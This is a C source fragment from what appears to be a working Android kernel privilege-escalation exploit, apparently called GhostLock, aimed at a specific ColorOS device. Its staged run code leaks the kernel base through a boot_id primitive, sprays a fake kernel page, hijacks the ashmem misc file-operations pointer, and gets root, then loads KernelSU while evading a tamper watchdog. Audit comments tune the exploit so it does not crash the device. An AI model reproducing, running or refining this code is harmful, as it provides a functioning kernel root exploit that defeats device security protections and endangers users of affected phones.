        uintptr_t parent_val = page_base;
        if (tgt && (tgt[0] == 'b' || tgt[0] == 'B')) {
          target = SLIDE_RANDOM_BOOT_ID_DATA;
          parent_val = SLIDE_LOGGERS_0_1;
          pr_info("FOPS_PI_ONLY: TARGET=bootid left=boot_id parent=loggers\n");
        } else if (tgt && (tgt[0] == 'f' || tgt[0] == 'F')) {
          parent_val = fake_fops;
          pr_info("FOPS_PI_ONLY: TARGET=fops left=misc.fops parent=fake_fops\n");
        } else {
          pr_info("FOPS_PI_ONLY: TARGET=misc left=misc.fops parent=page_base\n");
        }
        set_pselect_write_mode(target, parent_val, 1);
        pr_info("FOPS_PI_ONLY: mode=1 left=%016zx parent=%016zx page=%016zx "
                "fake_fops=%016zx task=%016zx\n",
                target, parent_val, page_base, fake_fops, fake_task);
      }
      fsync(STDERR_FILENO);
      run_main_route_threads();
      clear_pselect_write();
      /*
       * AUDIT C-5 (round 2, 2026-12-05): the default target of this diagnostic
       * IS *ashmem_misc.fops, so after a successful run the kernel points at
       * our sprayed page. The old code returned 0/2 here, exiting and freeing
       * the page → dangling fops → panic. Restore (or park) before returning.
       */
      misc_fops_maybe_fake = 1;
      restore_real_fops_or_park();
      pr_success("FOPS_PI_ONLY done cfi_step=%d consumer_success=%d "
                 "(alive if you see this)\n",
                 cfi_last_step, atomic_load(&consumer_success));
      fsync(STDERR_FILENO);
      return (cfi_last_step == 0 && atomic_load(&consumer_success) > 0) ? 0 : 2;
    }
  }

  {
    char *boot_only = getenv("GHOSTLOCK_BOOT_ID_LEAK_ONLY");
    if (boot_only && boot_only[0] == '1') {
      pr_info("BOOT_ID_LEAK_ONLY: pselect/GhostLock → boot_id kernel ptr "
              "(no perf, no FOPS/root)\n");
      fsync(STDERR_FILENO);
      boot_id_leaked_ptr = 0;
      boot_id_leak_is_kimage = 0;
      boot_id_leak_is_physmap = 0;
      if (!slide_leak_kernel_base()) {
        /* AUDIT A-10 (round 24): same defect class as the main path above —
         * pr_error() would exit(-1) after GhostLock has already dirtied the
         * boot_id render slot, leaving the device in the app-crash state with
         * nobody left to repair it. */
        pr_warning("BOOT_ID_LEAK_ONLY: slide stages failed "
                   "(polluted_attempts=%d) — 不再 exit\n",
                   slide_polluted_attempts);
        fsync(STDERR_FILENO);
        return 1;
      }
      if (!boot_id_leaked_ptr) {
        pr_warning("BOOT_ID_LEAK_ONLY: no kernel ptr in boot_id "
                   "(polluted_attempts=%d) — 不再 exit\n",
                   slide_polluted_attempts);
        fsync(STDERR_FILENO);
        return 2;
      }
      pr_success("BOOT_ID_LEAK_ONLY OK ptr=%016llx kimage=%d physmap=%d "
                 "kaslr_done=%d base=%016zx\n",
                 (unsigned long long)boot_id_leaked_ptr, boot_id_leak_is_kimage,
                 boot_id_leak_is_physmap, kaslr_done, kaslr_base);
      kimage_chain_probe();
      return 0;
    }
  }

  /*
   * a.so STAGE 3 order (ASO_完整攻击流程分析.md §4.1) — (no selinux write; UMH does a 1-byte permissive write after physrw):
   *   slide_leak_kernel_base()  GhostLock → boot_id parent ptr → KASLR
   * (perf_event_open IP-sampling REMOVED 2026-08-19: PKJ110 shell has no
   *  CAP_PERFMON → always EACCES; it never once succeeded.)
   REMOVED_SENTINEL_→ context=? / app crash).
   */
  pr_success("【1/7 KASLR泄漏】开始\n");
  fsync(STDERR_FILENO);

  if (!kaslr_done) {
    kaslr_done = 0;
    kaslr_base = 0;
    kaslr_slide = 0;
    boot_id_leaked_ptr = 0;
    boot_id_leak_is_kimage = 0;
    boot_id_leak_is_physmap = 0;

        fsync(STDERR_FILENO);
    if (!slide_leak_kernel_base()) {
      /*
       * AUDIT A-10 (round 24, 2026-12-12): was pr_error() -> exit(-1).
       *
       * That was the real reason the 2026-12-12 runs left a polluted boot_id
       * behind: slide's GhostLock write lands on EVERY attempt (the write IS
       * the primitive), so by the time we get here the render slot may already
       * point at the nfnetlink loggers array. exit(-1) then destroyed the only
       * process that could ever repair it — the repair lives downstream, in
       * try_cfi_stage()/restore_slide_boot_id(), and needs the configfs arb
       * write that only exists once *ashmem_misc.fops is hijacked.
       *
       * Exiting here is therefore strictly worse than returning: it converts a
       * recoverable miss into a device-wide app-crash condition that survives
       * until reboot. Return the failure and let the caller decide; the repair
       * attempt is made on the way out (see the polluted-attempt handling).
       */
      pr_warning("【失败 1/7 KASLR泄漏】pselect/boot_id 泄漏失败 "
                 "(polluted_attempts=%d) — 不再 exit，交给调用方恢复\n",
                 slide_polluted_attempts);
      fsync(STDERR_FILENO);
      return 3;
    }
    if (!kaslr_done) {
      pr_warning("【失败 1/7 KASLR泄漏】未取得 KIMAGE 基址 "
                 "(polluted_attempts=%d) — 不再 exit\n",
                 slide_polluted_attempts);
      kimage_chain_probe();
      fsync(STDERR_FILENO);
      return 3;
    }
    pr_success("【1/7 KASLR泄漏】成功\n");
    fsync(STDERR_FILENO);
  }

  if (!kaslr_done) {
    pr_warning("【失败】kaslr_done=0 (polluted_attempts=%d) — 不再 exit\n",
               slide_polluted_attempts);
    fsync(STDERR_FILENO);
    return 3;
  }

aso_after_kaslr:
  pin_to_core(CORE);
  pr_success("【2/7 内核页准备】开始\n");
  fsync(STDERR_FILENO);

  /*
   * Audit fix: abandon classic PAGE FOPS parent-store (device panics).
   * 1) Prefer SLIDE-class page always (SANITY3 survived); FOPS mode only
   *    for handler table when kaslr_done (util no longer arms misc.fops-8).
   * 2) put_fake_fops fills handlers when kaslr_done (leaf-safe head).
   * 3) Stack mode=1: *misc.fops = fake_fops|color
   * 4) custom path skips try_cfi — call try_cfi_stage after clear.
   */
  clear_pselect_write();
  /* FOPS payload now leaf-safe; use it when handlers needed, else SLIDE. */
  page_base = prepare_good_kernel_page(
      kaslr_done ? PAGE_PAYLOAD_FOPS : PAGE_PAYLOAD_SLIDE);
  if (!page_base || !fake_task || !fake_lock) {
    /*
     * AUDIT A-10 (round 24, 2026-12-12): was pr_error() -> exit(-1).
     *
     * This sits AFTER the slide stage, so the boot_id render slot may already
     * be dirty (slide_polluted_attempts > 0) while the fops hijack that would
     * allow a repair has NOT happened yet. Exiting here is the worst possible
     * combination: pollution done, repair impossible, process gone. Return and
     * let the funnel at the end of run_exploit() report the required reboot.
     */
    pr_warning("【失败 2/7 内核页准备】喷射未回收内核页 "
               "(slide polluted_attempts=%d) — 不再 exit\n",
               slide_polluted_attempts);
    fsync(STDERR_FILENO);
    return 1;
  }
  if (!fake_fops)
    fake_fops = page_base + FOPS_TABLE_OFF;

  pr_success("【2/7 内核页准备】成功\n");
  fsync(STDERR_FILENO);

  {
    char *dry = getenv("GHOSTLOCK_FOPS_DRYRUN");
    if (dry && dry[0] == '1') {
      pr_info("【FOPS_DRYRUN】页面就绪，跳过\n");
      return 0;
    }
  }

    /* Stack left-write *ashmem_misc.fops = fake_fops (mode=1). This is the
   * proven ASO FOPS path on PKJ110 (run38: FOPS PI route ok → pipe →
   * root init_tasks_prev). a.so SIMPLE parent-store layout needs its own
   * payload offsets (W0=0x13a0 etc) which we do not share. */
  pselect_child_node = 0;
  set_pselect_write_mode(data_addr(ASHMEM_MISC_FOPS), fake_fops, 1);
  /* Delay policy (facts): root-run-6 custom delay=0 + PI success=1 ALIVE;
   * root-run-25 and run127-131 (5x) custom delay=50000 → REBOOT right after
   * pselect RETURN. fops.c default for custom IS 0 (route ladder applies
   * only to non-custom). Do NOT force 50000 here; operator can still opt
   * in per-run: GHOSTLOCK_CUSTOM_DELAY=1 PSELECT_ROUTE_DELAY_USEC=50000. */
  if (!getenv("GHOSTLOCK_FOPS_MAX_ATTEMPTS"))
    setenv("GHOSTLOCK_FOPS_MAX_ATTEMPTS", "24", 0);

  pr_success("【3/7 FOPS劫持】开始\n");
  fsync(STDERR_FILENO);
  /* AUDIT C-4 (round 2): from the destructive store until the verified
   * restore, a fatal signal must not kill us. */
  arm_kernel_dirty_guard();
  run_main_route_threads();
  clear_pselect_write();

  if (atomic_load(&consumer_success) <= 0) {
    pr_warning("【失败 3/7 FOPS劫持】PI 路由未命中 consumer_success=%d "
               "cfi_step=%d\n", atomic_load(&consumer_success), cfi_last_step);
    fsync(STDERR_FILENO);
    /* AUDIT C-3 round 2: the custom route may have landed the store before
     * reporting a miss, so go through the barrier instead of exiting. */
    restore_real_fops_or_park();
    return 1;
  }
  pr_success("【3/7 FOPS劫持】成功\n");

  /* custom path skipped try_cfi — run it now (needs kaslr_done handlers) */
  {
    char *sc = getenv("GHOSTLOCK_FOPS_SKIP_CFI");
    if (sc && sc[0] == '1') {
      pr_success("【4/7 CFI验证】跳过\n");
    } else if (!try_cfi_stage()) {
      /*
       * AUDIT C-3 round 2: this used to pr_error() (exit) with
       * `*misc.fops` possibly still fake, despite the "fall through to
       * summary" comment. Restore/verify first, then fall through.
       */
      pr_warning("【失败 4/7 CFI验证】step=%d errno=%d\n",
                 cfi_last_step, cfi_last_errno);
      fsync(STDERR_FILENO);
      restore_real_fops_or_park();
    } else {
      atomic_store(&cfi_stage_done, 1);
    }
  }

  /* SOFT REBOOT (GHOSTLOCK_MAGICA_SOFT_REBOOT=1 only) FIRES HERE — after
   * try_cfi_stage restored + verified the real misc.fops. The parked root
   * child performs the zygote kill; killing earlier (run114) meant every
   * app spawned by the restarting framework opened ashmem through the
   * still-installed fake fops → app crashes. Default is OFF: run116
   * showed the zygote kill escalates to a full reboot (~45s) on this
   * ColorOS build, unloading KSU; clean-artifact runs (run115) stay
   * stable 55+ min with no kill and no tamper trip. */
  if (fire_magica_soft_reboot()) {
    pr_info("【软重启】已触发\n");
  }

  pr_info("【汇总】pid=%d cfi_done=%d kaslr=%d base=%016zx\n",
          getpid(), atomic_load(&cfi_stage_done), kaslr_done, kaslr_base);
  pr_info("【汇总】物理读写 r=%d w=%d rw64=%d/%d\n",
          physrw_read_ok, physrw_write_ok, physrw_read64_ok, physrw_write64_ok);
  if (pipe_prepare_child > 0) {
    /*
     * AUDIT A-10 (round 24, 2026-12-12): these were SYSCHK() = pr_error() =
     * exit(-1), and they sit IMMEDIATELY BEFORE restore_real_fops_or_park().
     * An exit here would skip the one call that restores *ashmem_misc.fops,
     * leaving the kernel pointing at a freed sprayed page -> PANIC_ON_OOPS on
     * the next open("/dev/ashmem"). kill() returns ESRCH when the child is
     * already reaped and waitpid() returns ECHILD in the same case; neither is
     * a reason to skip the restore barrier.
     */
    if (kill(pipe_prepare_child, SIGKILL) != 0 && errno != ESRCH) {
      pr_warning("【汇总】kill(pipe_prepare_child=%d) failed errno=%d "
                 "(continuing to restore)\n", pipe_prepare_child, errno);
    }
    if (waitpid(pipe_prepare_child, NULL, 0) < 0 && errno != ECHILD) {
      pr_warning("【汇总】waitpid(pipe_prepare_child=%d) failed errno=%d "
                 "(continuing to restore)\n", pipe_prepare_child, errno);
    }
    pipe_prepare_child = -1;
  }
  /*
   * AUDIT C-1/C-2 (round 2, 2026-12-05): single barrier — restore the real fops
   * table and verify it, or park. Previously this block was dead code (its gate
   * flag was only assigned after a pr_error() exit) and the two "stay alive"
   * loops sat behind pr_error() calls, so the protection never ran.
   */
  restore_real_fops_or_park();
  /* AUDIT C-4: the dirty window is closed once the real table is verified. */
  disarm_kernel_dirty_guard();

  /* Final verdict aligned with magica semantics: after the zygote soft
   * reboot ColorOS init restores selinux_enforcing to 1, so requiring
   * selinux_after==0 would misreport every successful magica run (run115
   * "incomplete" despite uid=0 + KSU live). Magica success = child got
   * root + magica stages done; plain mode keeps the permissive check.
   * UMH path: the kernel spawns the root sh asynchronously — root_child_done
   * /root_uid_after (cred-patch child only) stay 0, so the verdict consults
   * umh_root_done instead (set by install_child_root on UMH success). */
  if (umh_root_done) {
    pr_success("ROOT 成功\n");
    return 0;
  }
  if (root_child_done && root_uid_after == 0 &&
      (root_magica_done || setenforce_ret == 0)) {
    pr_success("ROOT 成功\n");
    /*
     * Magica jailbreak mode (KernelSU PR #3268) runs inside the root child
     * (spawn_root_child): after setuid(0) the child is full root and
     * performs kernelsu.ko load + (deferred) zygote soft reboot to dodge
     * the ColorOS 15s tamper watchdog. Env knobs:
     *   GHOSTLOCK_MAGICA=1                → enable stages in root child
     *   GHOSTLOCK_MAGICA_PORT=<n>         → adbd tcp port (default 5555)
     *   GHOSTLOCK_MAGICA_MODULE=<path>    → kernelsu.ko path
     *   GHOSTLOCK_MAGICA_ADB=1            → adb-root props (default off)
     *   GHOSTLOCK_EMBED_SU=1              → embedded su (default off)
     *   GHOSTLOCK_WALLPAPER=1             → wallpaper (default off)
     *   GHOSTLOCK_KEEP_MODULE=1           → keep .ko file (default off)
     *   GHOSTLOCK_MAGICA_SOFT_REBOOT=0    → skip soft reboot
     */
    return 0;
  }
  /*
   * AUDIT A-10 (round 24, 2026-12-12): was pr_error("ROOT 失败") -> exit(-1).
   *
   * Every failure path in run_exploit() funnels through here, and by the time
   * we reach it the slide stage may already have dirtied the boot_id render
   * slot (slide_polluted_attempts > 0). exit(-1) throws away the process that
   * still has an open /dev/ashmem fd and the KASLR state needed to repair it,
   * converting a failed run into "every newly forked app crashes until you
   * reboot" — exactly the 2026-12-12 on-device incident.
   *
   * The caller (main) must be free to decide: report the miss, stay alive if
   * the kernel is still dirty (restore_real_fops_or_park already handled that),
   * and leave the repair decision to code that can still act.
   */
  pr_warning("ROOT 失败 (slide polluted_attempts=%d, cfi_step=%d)\n",
             slide_polluted_attempts, cfi_last_step);
  fsync(STDERR_FILENO);
  if (slide_polluted_attempts > 0) {
    /*
     * We cannot repair from here: restoring the render slot needs the configfs
     * arb write, which needs *ashmem_misc.fops hijacked, and this path is the
     * one where that hijack never completed. Say so explicitly instead of
     * exiting silently — the operator needs to know a reboot is required, and
     * tools/start.sh surfaces the same warning from the shell side.
     */
    pr_warning("AUDIT A-10: /proc/sys/kernel/random/boot_id was dirtied %d "
               "time(s) by the slide stage and could NOT be repaired on this "
               "path (no arb-write). REBOOT is required before apps will "
               "launch cleanly.\n", slide_polluted_attempts);
    fsync(STDERR_FILENO);
  }
  return 1;
}
